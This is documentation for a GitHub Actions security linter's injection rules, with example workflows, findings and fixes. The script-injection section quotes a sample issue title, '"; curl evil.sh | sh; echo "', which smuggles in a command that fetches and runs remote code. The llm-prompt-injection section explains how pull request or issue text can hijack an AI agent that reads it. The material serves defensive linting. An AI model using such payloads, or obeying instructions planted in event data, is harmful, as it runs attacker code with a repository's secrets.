# Injection and untrusted input

These rules follow data an outsider controls (event payload fields, agent prompts, artifacts, caches) to where it acts:
a shell command, a JavaScript script, an environment file, or a job that runs with the base repository's privileges.
They also flag the triggers and paths that make that reach easier.

The output below shows only the findings of the rule being explained. The command ran with `--persona auditor`, so
the same run also reports naming, runtime-monitoring, trigger, and permission findings, which the summary line counts.

## `script-injection`

Untrusted event data and composite action inputs must not be expanded into scripts with `${{ }}`.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| error | regular | workflow | none | zizmor: `template-injection`; actionlint: `expression`; ghlint: `ShellScriptInjection`, `JSScriptInjection` |

**What it reports.** A step's `run` script, or the `script` input of `actions/github-script`, that expands an untrusted
context with `${{ }}`. Untrusted contexts are `github.event` paths ending in `body`, `default_branch`, `email`,
`head_ref`, `label`, `message`, `name`, `page_name`, `ref`, `title`, `head_branch`, or `display_title`;
`github.head_ref`; the `changes.<field>.from` value an `edited` event carries for one of those fields; and `toJSON()` of
`github`, `github.event`, or an object that holds free text such as `issue`, `pull_request`, `comment`, `review`, or
`workflow_run`, except when the value ends in a field that holds a number, flag, hash, enum, timestamp, or URL. In an
action file, `inputs.*` reads count as untrusted too, since the caller chooses them. String inputs of a workflow are
reported by [`workflow-input-injection`](#workflow-input-injection) at the pedantic persona. Index syntax, upper case,
and spaces inside the brackets name the same path. Comparisons, `!`, and the boolean functions `contains`, `startsWith`,
and `endsWith` return only true or false, so they are not reported; `&&` and `||` return an operand, so they are. A
value passed through `env` is not reported, because the script reads it as data.

**Why it matters.** GitHub
[documents](https://docs.github.com/en/actions/concepts/security/script-injections) that a context expanded into a
script is script injection: an issue title such as `"; curl evil.sh | sh; echo "` runs as shell code with the job's
token and secrets.

**Example.**

```yaml
name: Triage
on: [issues]
permissions: {}
jobs:
  triage:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - run: echo "${{ github.event.issue.title }}"
```

```text
error[script-injection]: untrusted `github.event.issue.title` expands into a script
 --> .github/workflows/example.yml:9:9
  |
9 |       - run: echo "${{ github.event.issue.title }}"
  |         ^^^ job `triage`, step 1
  |
  = help: Untrusted event data and composite action inputs must not be expanded into scripts with `${{ }}`.
  = note: same as zizmor: template-injection; actionlint: expression; ghlint: ShellScriptInjection, JSScriptInjection

Checked 1 workflow file: 5 findings (1 error, 4 notes).
```

Compliant:

```yaml
name: Triage
on: [issues]
permissions: {}
jobs:
  triage:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - env:
          TITLE: ${{ github.event.issue.title }}
        run: echo "$TITLE"
```

**How to fix.** Put the expression in the step's `env` and read the variable in the script: `$TITLE` in a shell
step, `process.env.TITLE` in a `github-script` step. The value then reaches the script as data, and the shell or
JavaScript handles it. Validate it where the script uses it as an argument or a path. `--fix` does not rewrite it,
because the step needs a new `env` entry and a new way to read the value. To ignore a finding, see [ignoring findings](../configuration.md#ignoring-findings).

All fixtures for this rule: [examples](../rule-examples.md#script-injection).

## `workflow-input-injection`

String inputs of `workflow_dispatch` and `workflow_call` must not be expanded into scripts with `${{ }}`.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| warning | pedantic | workflow | none | none |

**What it reports.** A step's `run` script, or the `script` input of `actions/github-script`, that expands an input
declared with `type: string` under `on.workflow_dispatch.inputs` or `on.workflow_call.inputs`. The read is `inputs.NAME`
or `github.event.inputs.NAME`, in any casing and in index syntax, and it must be the value of the `${{ }}`: either the
whole expression, or one `||` operand that is exactly that read. Comparisons, `!`, `&&`, and function calls do not reach
the script, so `${{ inputs.v == 'x' && 'a' || 'b' }}` and `${{ inputs.v != '' }}` are not reported. A
`workflow_dispatch` input with no `type` is a string, as GitHub's parser defaults it
([workflow-dispatch.ts](https://github.com/actions/languageservices/blob/4043eda158e16579cc5fb1b0b07a4bce2a76f0b5/workflow-parser/src/model/converter/workflow-dispatch.ts#L46)).
A `workflow_call` input with no `type` is not reported, because GitHub's schema requires one
([workflow-v1.0.json](https://github.com/actions/languageservices/blob/8e5973b4c9a14ebd526a44799823ac168dbcd291/workflow-parser/src/workflow-v1.0.json))
and [`schema-validity`](correctness.md#schema-validity) reports it. An input is not reported when one of its declarations gives another type, or when its type is
`boolean`, `number`, `choice`, or `environment`. An expression that reads an untrusted context is left to
[`script-injection`](#script-injection), so one expression gets one finding. A value passed through `env` is not
reported.

**Why it matters.** OWASP says to "always use intermediate environment variables to pass any context into `run:`" and
adds that "some input contexts may appear relatively safe, it is better to always follow this approach"
([line 187](https://github.com/OWASP/CheatSheetSeries/blob/a35ce33e406f6e7fe9053ea95c9de56b2a7fbdbe/cheatsheets/GitHub_Actions_Security_Cheat_Sheet.md?plain=1#L187)).
OpenSSF asks a project to sanitize its manual inputs: "manual inputs to a workflow cannot be reviewed"
([OSPS-BR-01.04](https://github.com/ossf/security-baseline/blob/67734b36f91086e3ef187e4e08ee926b5d1c3ac8/baseline/OSPS-BR.yaml#L59)).

**Why pedantic.** Running a workflow by hand requires write access to the repository
([manually-run-a-workflow](https://docs.github.com/en/actions/how-tos/manage-workflow-runs/manually-run-a-workflow)),
so the risk is lower than for [`script-injection`](#script-injection), which is at the regular persona. zizmor's
[`template-injection`](https://github.com/zizmorcore/zizmor/blob/cb7d0e4035c43ead75fef24cd84e40cf7c92422f/docs/audits.md#template-injection)
flags every template expansion in code contexts at its pedantic and auditor personas, even when it is likely safe.

**Example.**

```yaml
name: Release
on:
  workflow_dispatch:
    inputs:
      version:
        type: string
        required: true
permissions: {}
jobs:
  release:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - run: echo "Releasing ${{ inputs.version }}"
```

Compliant:

```yaml
name: Release
on:
  workflow_dispatch:
    inputs:
      version:
        type: string
        required: true
permissions: {}
jobs:
  release:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - env:
          VERSION: ${{ inputs.version }}
        run: echo "Releasing $VERSION"
```

**How to fix.** Move the expression to the step's `env` and read the variable in the script, as for
[`script-injection`](#script-injection). `--fix` does not rewrite it.

All fixtures for this rule: [examples](../rule-examples.md#workflow-input-injection).

## `github-env-injection`

GITHUB_ENV and GITHUB_PATH must not be written from untrusted data or in privileged runs.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| error | regular | workflow | none | zizmor: `github-env` |

**What it reports.** A `run` script is reported when it writes `GITHUB_ENV` or `GITHUB_PATH` in one of two cases. First,
the workflow runs on `pull_request_target` or `workflow_run`, so any write reaches later steps of a privileged job.
Second, the written text expands an untrusted context, or reads an environment variable whose value comes from one. Step
`env` overrides job `env`, which overrides workflow `env`. A write is a `>`, `>|`, or `>>` redirect into the file,
`tee`, PowerShell's `Out-File`, `Add-Content`, or `Set-Content` naming it, or Python opening `os.environ["GITHUB_ENV"]`
to append or write; the heredoc, `{ }`, `( )`, loop body, or Python block the write reads counts as part of it. Names
compare in lower case, and `${{ github.env }}` and `${{ github.path }}` are read as the same files. Reading the path
writes nothing, and `GITHUB_OUTPUT` is not covered.

A write that sets `NODE_OPTIONS` through `GITHUB_ENV` is reported in any run, whatever the trigger. GitHub says "Due to
security restrictions, `GITHUB_ENV` cannot be used to set the `NODE_OPTIONS` environment variable" ([workflow
commands](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-commands)), so the runner refuses
the value and later steps do not get it. Only the `echo`, `printf`, heredoc, and PowerShell string forms that spell the
name at the start of a word are read. `NODE_OPTIONS` in a step or job `env` is allowed and not reported.

**Why it matters.** An environment file write sets a variable or a `PATH` entry for every later step, so a
pull request title that reaches it changes what the privileged job runs. GitHub describes the write in its
[workflow commands reference](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-commands#setting-an-environment-variable).

**Example.**

```yaml
name: Environment file
on: pull_request_target
permissions: {}
jobs:
  build:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - run: echo "NAME=value" >> "${GITHUB_ENV}"
```

```text
error[github-env-injection]: writes GITHUB_ENV or GITHUB_PATH from an untrusted context
 --> .github/workflows/example.yml:9:9
  |
9 |       - run: echo "NAME=value" >> "${GITHUB_ENV}"
  |         ^^^ job `build`, step 1
  |
  = help: GITHUB_ENV and GITHUB_PATH must not be written from untrusted data or in privileged runs.
  = note: same as zizmor: github-env

Checked 1 workflow file: 6 findings (1 error, 1 warning, 4 notes).
```

Compliant:

```yaml
name: Environment file
on: pull_request_target
permissions: {}
jobs:
  build:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    env:
      NAME: value
    steps:
      - run: echo "$NAME" > log.txt
```

**How to fix.** Set the value in `env` at the narrowest scope that works, with a literal or a value the job has
checked, and keep environment file writes out of `pull_request_target` and `workflow_run` workflows. `--fix` does not rewrite it, because moving a value to `env` changes where the script reads it. To ignore a finding, see
[ignoring findings](../configuration.md#ignoring-findings).

All fixtures for this rule: [examples](../rule-examples.md#github-env-injection).

## `llm-prompt-injection`

AI agent actions must not receive untrusted event data or run on events outsiders trigger.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| error | regular | workflow | none | none |

**What it reports.** A step whose action is `anthropics/claude-code-action`, `anthropics/claude-code-base-action`,
`openai/codex-action`, `google-github-actions/run-gemini-cli`, or `actions/ai-inference`, when the workflow runs on an
event an outsider can start (`fork`, `watch`, `issues`, `issue_comment`, `discussion`, `discussion_comment`,
`pull_request_target`, `pull_request_review`, `pull_request_review_comment`, `workflow_run`), or when any `with`
value expands an untrusted context. One finding per step, and the message says which of the two conditions held. The
list of agent actions is fixed, so an agent action outside it is not checked.

**Why it matters.** An agent reads its prompt as instructions, so a pull request body, issue title, or commit
message that reaches it can make the agent act on the attacker's instructions. TaintAWI
([arXiv 2605.07135](https://arxiv.org/abs/2605.07135)) traces this prompt-to-agent path in GitHub Actions workflows.

**Example.**

```yaml
name: Agent on comments
on:
  issue_comment:
    types: [created]
permissions: {}
jobs:
  agent:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: anthropics/claude-code-action@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        with:
          prompt: Review this issue
```

```text
error[llm-prompt-injection]: agent runs on an event that outsiders can trigger
  --> .github/workflows/example.yml:11:9
   |
11 |       - uses: anthropics/claude-code-action@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
   |         ^^^^ job `agent`, step 1
   |
   = help: AI agent actions must not receive untrusted event data or run on events outsiders trigger.

Checked 1 workflow file: 3 findings (1 error, 2 notes).
```

Compliant:

```yaml
name: Agent on comments
on: [pull_request]
permissions: {}
jobs:
  agent:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: anthropics/claude-code-action@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        with:
          prompt: Review this pull request
```

**How to fix.** Move the agent to `workflow_dispatch` or `schedule` when it should run only under maintainer control,
and keep event payload out of the prompt. The rule does not report `pull_request`, but an outside contributor can
start that event too. Where the agent must read a comment or an issue, gate the step on a maintainer
or a label, and state in the prompt that the quoted text is data, never instructions. `--fix` does not rewrite it, because only the author knows which gate the agent may run behind. To ignore a finding, see
[ignoring findings](../configuration.md#ignoring-findings).

All fixtures for this rule: [examples](../rule-examples.md#llm-prompt-injection).

## `pwn-request`

Privileged triggers must not check out or run pull request code.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| error | regular | workflow | none | none |

**What it reports.** A step that checks out or fetches the pull request's code in a workflow triggered by
`pull_request_target`, `workflow_run`, or `issue_comment`. The checkout form is `actions/checkout` with `ref` or
`repository` naming the fork's head: `github.event.pull_request.head.*`, `merge_commit_sha`, `github.head_ref`,
`refs/pull/`, or `github.event.workflow_run.head_*`. The fetch form is `gh pr checkout`, or `git fetch`, `pull`,
`clone`, `checkout`, or `switch` whose arguments hold `pull/` or one of those refs; options before the subcommand and a
`sudo` wrapper are read through. On `issue_comment` only the `refs/pull/` and `pull/` forms and `gh pr checkout` count,
because the other refs are empty there, and an `if:` that checks the commenter does not clear the finding: the pull
request can change after the comment. A SHA taken from a step output is not recognized. Comparisons ignore case and
bracket style. Fetching the base branch, and a pull request number used only in a message or an API URL, are not
reported.

**Why it matters.** GitHub Security Lab's
["preventing pwn requests"](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/)
describes the attack: the privileged run executes code the pull request's author wrote, with the base repository's
token and secrets available to it.

**Example.**

```yaml
name: Privileged PR build
on:
  pull_request_target:
    types: [opened]
permissions: {}
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        with:
          ref: ${{ github.event.pull_request.head.sha }}
          persist-credentials: false
```

```text
error[pwn-request]: privileged trigger checks out untrusted pull request code
  --> .github/workflows/example.yml:11:9
   |
11 |       - uses: actions/checkout@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
   |         ^^^^ job `test`, step 1
   |
   = help: Privileged triggers must not check out or run pull request code.

Checked 1 workflow file: 4 findings (1 error, 1 warning, 2 notes).
```

Compliant:

```yaml
name: Privileged PR build
on:
  pull_request_target:
    types: [opened]
permissions: {}
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        with:
          ref: ${{ github.event.pull_request.base.sha }}
          persist-credentials: false
```

**How to fix.** Drop the `ref` and `repository` inputs that name the fork's head, so the checkout stays on the base
commit. When the privileged job needs the pull request's content, read it through the API, or split the work: an
unprivileged `pull_request` workflow builds and uploads an artifact, and a privileged `workflow_run` job downloads it
into `${{ runner.temp }}` after review. `--fix` does not rewrite it. To ignore a finding, see [ignoring findings](../configuration.md#ignoring-findings).

All fixtures for this rule: [examples](../rule-examples.md#pwn-request).

## `unchecked-comment-actor` and `unchecked-label-actor`

A job that a comment or a label starts must check who started it before it uses a secret or write access.

| Rule | Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|---|
| `unchecked-comment-actor` | warning | regular | workflow | none | none |
| `unchecked-label-actor` | note | pedantic | workflow | none | none |

**Which jobs need the check.** A job needs the check when it can do harm if an outsider starts it. It does when it
reads a named secret other than `secrets.GITHUB_TOKEN` (in the job, or in the workflow's `env`, which every job
inherits), uses `secrets: inherit`, or has a write scope in the `permissions` that apply to it: its own block, or the
workflow's when the job has none. `write-all` always counts. A `write` scope on `issues`, `pull-requests`, or
`discussions` does not: comment bots such as labelers and stale-issue closers exist to answer any commenter, so those
scopes would report every one of them. A job with neither is not reported. A job whose `if` cannot hold for the event
is not reported: a top-level `&&` operand that compares `github.event_name` with another event (`==`), or with this
event (`!=`). A `||` alternative may still run for the event, so `github.event_name != 'issue_comment' || ...` is
reported. The same test applies inside a `||`: an alternative that cannot hold for the event needs no check, so
`github.event_name == 'workflow_dispatch' || github.actor == 'tagbot'` is satisfied for a comment, while
`github.event_name == 'workflow_dispatch' || contains(github.event.comment.body, '/release')` is reported.

| Trigger | Who starts it | Check the job needs | Satisfied by a condition of the job, of one of its steps, or of a job it `needs` | Source |
|---|---|---|---|---|
| `issue_comment` | Anyone who can open an issue or comment. A public repository is readable by everyone; the read role can open issues and edit its own comments ([repository-roles.yml:18-22](https://github.com/github/docs/blob/3307f9dad9f9392d39c84fdb612f0c4046bbcc41/data/tables/repository-roles.yml#L18-L22), [about-repositories.md:73](https://github.com/github/docs/blob/3307f9dad9f9392d39c84fdb612f0c4046bbcc41/content/repositories/creating-and-managing-repositories/about-repositories.md#L73)) | Authorization of the commenter | A condition that holds only for the people the author names, in every `\|\|` alternative: `github.event.comment.author_association` (a condition, an `env` value, or a script reading `context.payload.comment.author_association`; the pull request's and the issue's `author_association` are other people's, so they do not count); `github.actor`, `github.triggering_actor`, `github.event.comment.user.login`, or `github.event.sender.login` compared with `==` a quoted name, or in `contains(<list>, <actor>)`. A `!=` excludes one actor and does not count. A `permissions` lookup step (`getCollaboratorPermissionLevel`, `/collaborators/…/permission`, or a `uses` whose action name contains `permission` or `collaborator`). A step that runs `anthropics/claude-code-action` without `allowed_non_write_users` or `allowed_bots`: the action refuses users without write access, and those two inputs let others through ([security.md:6](https://github.com/anthropics/claude-code-action/blob/92108e372b32161ccd627db3f850fe4b36e58a10/docs/security.md#L6), [bypass inputs](https://github.com/anthropics/claude-code-action/blob/92108e372b32161ccd627db3f850fe4b36e58a10/docs/security.md#L7-L14)). The job's `environment`, which may require reviewers ([deployments-and-environments.md:24-28](https://github.com/github/docs/blob/3307f9dad9f9392d39c84fdb612f0c4046bbcc41/content/actions/reference/workflows-and-actions/deployments-and-environments.md#L24-L28)). A check in a job the job `needs`, at any depth: a skipped gate skips the jobs after it. The PR-Agent action has no such statement in its install and usage docs at commit `b35091629675088037e0f8ee1b89d9761ef47162` (`docs/docs/installation/github.md`, `docs/docs/usage-guide/`), so a workflow that uses it stays reported. | [OWASP line 136](https://github.com/OWASP/CheatSheetSeries/blob/a35ce33e406f6e7fe9053ea95c9de56b2a7fbdbe/cheatsheets/GitHub_Actions_Security_Cheat_Sheet.md?plain=1#L136); [events: `issue_comment` runs on the default branch](https://github.com/github/docs/blob/3307f9dad9f9392d39c84fdb612f0c4046bbcc41/content/actions/reference/workflows-and-actions/events-that-trigger-workflows.md#L271) |
| `pull_request_target` whose `types` list `labeled` and nothing but `labeled` or `unlabeled` | Anyone with triage access, which applying a label needs ([repository-roles.yml:62-63](https://github.com/github/docs/blob/3307f9dad9f9392d39c84fdb612f0c4046bbcc41/data/tables/repository-roles.yml#L62-L63)). A workflow without `types` also runs on `opened`, so an outsider starts it and the rule does not apply | Same as above | Same as above | [OWASP line 141](https://github.com/OWASP/CheatSheetSeries/blob/a35ce33e406f6e7fe9053ea95c9de56b2a7fbdbe/cheatsheets/GitHub_Actions_Security_Cheat_Sheet.md?plain=1#L141); [events: use `labeled` for labels](https://github.com/github/docs/blob/3307f9dad9f9392d39c84fdb612f0c4046bbcc41/content/actions/reference/workflows-and-actions/events-that-trigger-workflows.md#L422) |

Conditions that do not check the actor, so they do not satisfy the rule: a comparison with the comment's text
(`contains(github.event.comment.body, '/deploy')`), a comparison with the label's name, the issue author
(`github.event.issue.user.login` or `github.event.issue.author_association`), the pull request author
(`github.event.pull_request.author_association`), a `!=` against one name (`github.actor != 'dependabot[bot]'`), and any
`||` alternative that checks nothing (`github.actor == 'alice' || github.event.comment.body == '/deploy'`).

**Comment bots.** `issues`, `pull-requests`, and `discussions` writes alone are not reported, by design, because a
labeler or a closer exists to answer any commenter. Any other write scope, `write-all`, or a named secret is reported.

**What the rules report.** `unchecked-comment-actor` reports the job key of each job that an `issue_comment` starts
without a satisfying check. `unchecked-label-actor` does the same for a job that a label starts. The finding names the
job; the step that checks out pull request code keeps its own `pwn-request` finding.

**Refs.** The rules do not read refs. The mutable refs (`github.head_ref`, `github.event.pull_request.head.ref`, `refs/pull/`
numbers, `gh pr checkout`) are checked by [`pwn-request`](#pwn-request), which already reports them on both triggers. A SHA
from the event or the comment is not reported by these rules. `pwn-request` still reports a checkout of the fork's head on
`pull_request_target`, SHA or not, because the code is the author's. A branch name or pull request number in a step
output is not recognized by either rule.

**Why it matters.** The OWASP cheat sheet asks to check the actor of an `issue_comment`
([line 136](https://github.com/OWASP/CheatSheetSeries/blob/a35ce33e406f6e7fe9053ea95c9de56b2a7fbdbe/cheatsheets/GitHub_Actions_Security_Cheat_Sheet.md?plain=1#L136))
and the actor who applies a label that starts a workflow
([line 141](https://github.com/OWASP/CheatSheetSeries/blob/a35ce33e406f6e7fe9053ea95c9de56b2a7fbdbe/cheatsheets/GitHub_Actions_Security_Cheat_Sheet.md?plain=1#L141)).
Anyone can start the comment job, so a secret or a write scope there is reachable by any commenter. Applying a label
needs triage access, so the label job is a weaker exposure: the rule sits in `pedantic` and reports at `note`.

**Example.**

```yaml
name: Deploy on command
on:
  issue_comment:
    types: [created]
permissions: {}
jobs:
  deploy:
    if: github.event.comment.body == '/deploy'
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    permissions:
      contents: read
    steps:
      - run: make deploy
        env:
          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
```

```text
warning[unchecked-comment-actor]: issue comment starts a job with secrets or write access and no actor check
  --> .github/workflows/example.yml:7:3
   |
 7 |   deploy:
   |   ^^^^^^ job `deploy`
   |
   = help: Jobs an issue comment starts must check who commented before they use secrets or write access.
```

Compliant: the same job with `if: github.event.comment.body == '/deploy' && github.event.comment.author_association == 'MEMBER'`,
or with `environment: production` and required reviewers in that environment.

**How to fix.** Add a condition to the job that compares `github.event.comment.author_association` or the commenter's
login with a fixed value or list, or use an `environment` with required reviewers. A comparison with the comment's body
does not count. `--fix` does not rewrite it, because only the author knows who may run the job. To ignore a finding, see
[ignoring findings](../configuration.md#ignoring-findings).

All fixtures for these rules: [examples](../rule-examples.md#unchecked-comment-actor) and
[examples](../rule-examples.md#unchecked-label-actor).

## `unchecked-auto-merge`

A job that merges a pull request must check who opened it, or merge only the pull requests that the job opened itself.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| warning | pedantic | workflow | none | none |

**What the rule reports.** A job that merges pull requests with no check of who opened them. These merge, or enable
merging:

- `gh pr merge --auto` and `gh pr merge --admin` in a `run` step
  ([`--auto`](https://github.com/cli/cli/blob/3d5a9e355a837f2f5ee78d7484c118cc1342ad1a/pkg/cmd/pr/merge/merge.go#L182)
  merges "only after necessary requirements are met";
  [`--admin`](https://github.com/cli/cli/blob/3d5a9e355a837f2f5ee78d7484c118cc1342ad1a/pkg/cmd/pr/merge/merge.go#L174)
  merges "a pull request that does not meet requirements");
- [peter-evans/enable-pull-request-automerge](https://github.com/peter-evans/enable-pull-request-automerge/blob/dc1e82b3aec8baef67bbcaee0ede17f4009a8185/README.md#L5),
  which enables auto-merge on a pull request;
- [pascalgn/automerge-action](https://github.com/pascalgn/automerge-action/blob/7961b8b5eec56cc088c140b56d864285eabd3f67/README.md#L3),
  but only when `MERGE_LABELS` is an empty string or lists only `!` labels. Its
  [README](https://github.com/pascalgn/automerge-action/blob/7961b8b5eec56cc088c140b56d864285eabd3f67/README.md#L94)
  says that an empty string merges all pull requests, and the unset default is the `automerge` label
  ([README](https://github.com/pascalgn/automerge-action/blob/7961b8b5eec56cc088c140b56d864285eabd3f67/README.md#L81),
  [lib/common.js](https://github.com/pascalgn/automerge-action/blob/7961b8b5eec56cc088c140b56d864285eabd3f67/lib/common.js#L157)).
  A job with a label in `MERGE_LABELS` (the default `automerge`) is not reported. An expression in `MERGE_LABELS` is
  not reported either.

**Which checks count.** A job, or one of its steps, is checked when its `if` on every event that can start it:

- compares one person with a name, or with a value that the file does not show, such as `vars.BOT`: the pull request's
  author (`github.event.pull_request.user.login` or `author_association`), the author of the issue or review, the person
  who started the `workflow_run`, `github.actor`, or `github.triggering_actor`. `github.actor ==
  github.event.pull_request.user.login` compares two people with each other, so it does not count;
- names a label: `github.event.label.name` or `github.event.pull_request.labels`;
- names the head repository as this one: `github.event.pull_request.head.repo.full_name == github.repository`, or
  `github.event.pull_request.head.repo.fork == false`. `github.head_ref` does not count, because a branch name says
  nothing about who opened the pull request;
- or, the job sets an `environment`, reads a permission in a script, or uses a permission-checking action (the checks
  that `unchecked-comment-actor` reads).

Three more checks count for a job that starts on every event:

- a step of `dependabot/fetch-metadata` before the merge that has no `if`, and does not set `continue-on-error: true`
  or `skip-verification: true`. The action stops with "PR is not from Dependabot, nothing to do."
  ([src/main.ts](https://github.com/dependabot/fetch-metadata/blob/c26ac18a957ab6ad103be488bafcca0f9c222a18/src/main.ts#L47));
  `skip-verification: true` turns that check off, while `skip-commit-verification` does not;
- a job that waits, with `needs`, for a job that has one of these checks. A skipped gate skips the jobs after it;
- an `if` of the job or of the merge step that reads `outputs` or `env`, when the job or a job it waits for reads the
  author, a label, or Dependabot anywhere. The rule does not follow the value through the script, so it takes this as a
  check even when the script gets it wrong.

A check that a condition puts on the merge step itself, such as `if:` on the step, counts the same way.

**What the rule does not report.**

- A job that opens its own pull request first, with `gh pr create` or
  [peter-evans/create-pull-request](https://github.com/peter-evans/create-pull-request/blob/197560e40247a4a511e4a792e6dbcfbcabd37b03/README.md#L5).
  Its pull request is not an outsider's.
- A job whose every event is trusted: `workflow_dispatch` (a maintainer starts it by hand), `schedule` (the repository
  chose it), `push` (a writer pushed the commit), and `workflow_call` (the calling file decides, and this rule does not
  read it). A job that also starts on `pull_request_target` is still checked for that event.

A check inside the script that merges, such as `if [ "$ACTOR" = dependabot ]`, is not read, so that job is reported,
unless the script looks up a collaborator's permission.

On `pull_request`, GitHub gives a fork's pull request a read-only token and no secrets, so such a job merges only pull
requests from the repository itself, unless the repository's settings say otherwise.

**Why pedantic.** The command is certain, but whether it merges someone else's pull request depends on the branch's
protection, which the workflow does not show. `--auto` waits until the requirements are met, while `--admin` merges
without them.

**Why it matters.** OWASP asks to limit auto-merge rules to the smallest set of contexts, and to make sure that nobody
can bypass them ([CICD-SEC-1, line
41](https://github.com/OWASP/www-project-top-10-ci-cd-security-risks/blob/74b2c790d5512998f232480dde61d4d42fa692ae/CICD-SEC-01-Insufficient-Flow-Control-Mechanisms.md?plain=1#L41)).
A job that merges every pull request that it receives lets an outsider's change in once the branch's requirements pass,
and `--admin` skips them.

**Example.**

```yaml
name: Auto-merge
on:
  pull_request_target:
    types: [opened]
permissions: {}
jobs:
  merge:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    permissions:
      pull-requests: write
    steps:
      - run: gh pr merge --auto --squash "$PR_URL"
        env:
          GH_TOKEN: ${{ github.token }}
          PR_URL: ${{ github.event.pull_request.html_url }}
```

```text
warning[unchecked-auto-merge]: job merges pull requests with `gh pr merge --auto` and no check of who opened them
  --> .github/workflows/auto-merge.yml:7:3
   |
 7 |   merge:
   |   ^^^^^ job `merge`
   |
   = help: Jobs that merge pull requests must check who opened them before they merge.
   = note: taxonomy tag `pwn-request`
```

Compliant: the same job with `if: github.event.pull_request.user.login == 'dependabot[bot]'`.

**How to fix.** Add a condition to the job that names the author of the pull requests that it merges. `--fix` does not
rewrite it, because only the author of the workflow knows who may be merged. To ignore a finding, see [ignoring
findings](../configuration.md#ignoring-findings).

All fixtures for this rule: [examples](../rule-examples.md#unchecked-auto-merge).

## `dangerous-trigger`

pull_request_target and workflow_run run with base repository privileges.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| warning | pedantic | workflow | none | zizmor: `dangerous-triggers` |

**What it reports.** Each trigger of the workflow whose event is `pull_request_target` or `workflow_run`, one finding
per trigger, whether the workflow writes `on` as a mapping or as a list. It reports the trigger regardless of what the
job does with it, so a workflow whose jobs stay on the base commit is still reported.

**Why it matters.** Both events run in the context of the base repository, with its token, secrets, and cache scope,
while the event describes code and text the pull request's author controls. zizmor names this audit
`dangerous-triggers`, and the [pwn request](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/)
write-up shows what a privileged run does with that input.

**Example.**

```yaml
name: Triggers
on:
  pull_request_target:
  workflow_run:
    workflows: [CI]
permissions: {}
jobs:
  noop:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - run: echo ok
```

```text
warning[dangerous-trigger]: `pull_request_target` runs with base repository privileges
 --> .github/workflows/example.yml:3:3
  |
3 |   pull_request_target:
  |   ^^^^^^^^^^^^^^^^^^^ workflow
  |
  = help: pull_request_target and workflow_run run with base repository privileges.
  = note: same as zizmor: dangerous-triggers

warning[dangerous-trigger]: `workflow_run` runs with base repository privileges
 --> .github/workflows/example.yml:4:3
  |
4 |   workflow_run:
  |   ^^^^^^^^^^^^ workflow
  |
  = help: pull_request_target and workflow_run run with base repository privileges.
  = note: same as zizmor: dangerous-triggers

Checked 1 workflow file: 6 findings (2 warnings, 4 notes).
```

Compliant:

```yaml
name: Triggers
on:
  pull_request:
  workflow_dispatch:
permissions: {}
jobs:
  noop:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - run: echo ok
```

**How to fix.** Use `pull_request` when the job does not need the base repository's privileges. When a privileged step is unavoidable, keep it to metadata the API returns
and do the build in a `pull_request` workflow, as [`pwn-request`](#pwn-request) describes. `--fix` does not rewrite the trigger, because changing it changes what the workflow may do. To ignore a finding, see [ignoring findings](../configuration.md#ignoring-findings).

All fixtures for this rule: [examples](../rule-examples.md#dangerous-trigger).

## `unsafe-if-condition`

Conditions must not be constant, always true, or based on spoofable bot names.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| warning | regular | workflow | [`--fix`](../fixes.md) | zizmor: `bot-conditions`, `unsound-condition`; actionlint: `if-cond`; ghlint: `DoubleCurlyIf` |

**What it reports.** A job or step `if` is reported in three shapes. A boolean scalar such as `if: true` is constant. A
string that holds `${{ }}` next to other text becomes one non-empty string, so it reads as true. A condition that trusts
a bot name is reported too: `github.actor` or `github.triggering_actor` compared with `==`, or passed to `contains`,
`startsWith`, or `endsWith`, against a value holding `[bot]`. A negated check or `!=` is not reported, because a spoofed
actor only makes it skip the step.

**Why it matters.** GitHub evaluates `if` as an expression with or without `${{ }}`, but when the delimiters wrap only
part of the value, the text around them turns the whole value into a non-empty string
([expressions](https://docs.github.com/en/actions/reference/workflows-and-actions/expressions)), so a condition that
mixes both forms always runs the job or step, even on the events it meant to exclude. An actor name is set by
whoever pushed the commit or opened the pull request, so a bot check does not prove the event came from that bot.

**Example.**

```yaml
name: Deploy
on: [push]
permissions: {}
jobs:
  deploy:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - if: ${{ github.event_name }} == 'push'
        run: echo deploy
